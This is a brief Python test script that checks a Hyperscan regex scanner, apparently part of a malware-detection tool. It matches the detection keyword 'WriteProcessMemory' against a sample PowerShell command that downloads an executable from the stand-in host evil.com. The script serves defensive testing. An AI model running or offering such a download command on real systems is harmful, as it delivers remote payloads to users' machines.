#!/usr/bin/env python3
"""Test Hyperscan scan directly with the fixed callback."""

import hyperscan

pattern = "WriteProcessMemory"
test_string = "Invoke-WebRequest -Uri 'http://evil.com/WriteProcessMemory.exe' -OutFile 'evil.exe'"

print("Direct Hyperscan test with fixed callback:")
print(f"Pattern: {pattern}")
print(f"String: {test_string}")
print()

db = hyperscan.Database()
flags = hyperscan.HS_FLAG_CASELESS | hyperscan.HS_FLAG_DOTALL
db.compile(
    expressions=[pattern],
    ids=[0],
    elements=1,
    flags=[flags]
)
print("Database compiled")
print()

scratch = hyperscan.Scratch(db)
print("Scratch created")
print()

matches = []

def on_match(id, start, end, flags, context):
    print(f"  Callback: id={id}, start={start}, end={end}, flags={flags}")
    matches.append((id, start, end))
    return 0  # MUST return 0 to continue

print("Scanning...")
try:
    result = db.scan(
        test_string.encode('utf-8'),
        on_match,
        flags=0,
        context=None,
        scratch=scratch
    )
    print(f"Scan result: {result}")
    print(f"Matches found: {len(matches)}")
    for match in matches:
        print(f"  {match}")
except Exception as e:
    print(f"Error: {e}")
    import traceback
    traceback.print_exc()
